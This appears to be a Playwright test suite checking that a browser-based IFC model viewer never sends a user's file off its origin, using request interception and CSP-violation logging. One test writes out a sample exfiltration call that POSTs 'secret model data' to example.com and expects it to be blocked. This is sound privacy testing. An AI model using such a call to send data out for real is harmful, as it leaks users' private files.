import { expect, test } from "@playwright/test";
import { loadFixture, openApp, selectInTree } from "./helpers";

test.describe("privacy: the IFC file never leaves the browser", () => {
  test("no request goes to another origin, and nothing is uploaded, during a full session", async ({ page, baseURL }) => {
    const origin = new URL(baseURL!).origin;
    const foreign: string[] = [];
    const uploads: string[] = [];
    // Intercept every request: block and record anything leaving the app's origin.
    await page.route("**/*", (route) => {
      const req = route.request();
      const url = req.url();
      if (req.method() !== "GET" || req.postDataBuffer()?.length) uploads.push(`${req.method()} ${url}`);
      if (!url.startsWith(origin) && !url.startsWith("data:") && !url.startsWith("blob:")) {
        foreign.push(url);
        return route.abort("blockedbyclient");
      }
      return route.continue();
    });
    page.on("websocket", (ws) => foreign.push(`websocket ${ws.url()}`));
    // The CSP stops foreign requests before they reach the network, so also record every attempt it blocked.
    await page.addInitScript(() => {
      (window as unknown as { __csp: string[] }).__csp = [];
      document.addEventListener("securitypolicyviolation", (e) =>
        (window as unknown as { __csp: string[] }).__csp.push(`${e.violatedDirective} ${e.blockedURI}`),
      );
    });

    const response = await page.goto("/");
    expect(response!.headers()["content-security-policy"]).toContain("connect-src 'self'");
    await page.waitForFunction(() => window.__bim1?.ready);
    await loadFixture(page);
    await selectInTree(page, "Wall South", "IFCWALL");
    await page.locator("#btn-isolate").click();
    await page.locator("#btn-showall").click();
    await page.locator("#btn-fit").click();
    await page.waitForTimeout(1000);

    expect(foreign, "requests to other origins").toEqual([]);
    expect(await page.evaluate(() => (window as unknown as { __csp: string[] }).__csp), "blocked attempts (CSP violations)").toEqual([]);
    expect(uploads, "non-GET requests or request bodies").toEqual([]);
  });

  test("the Content-Security-Policy blocks an attempt to send data elsewhere", async ({ page }) => {
    await openApp(page);
    await loadFixture(page);
    const result = await page.evaluate(async () => {
      try {
        await fetch("https://example.com/exfiltrate", { method: "POST", body: "secret model data" });
        return "sent";
      } catch (e) {
        return `blocked: ${(e as Error).name}`;
      }
    });
    expect(result).toMatch(/^blocked/);
  });
});
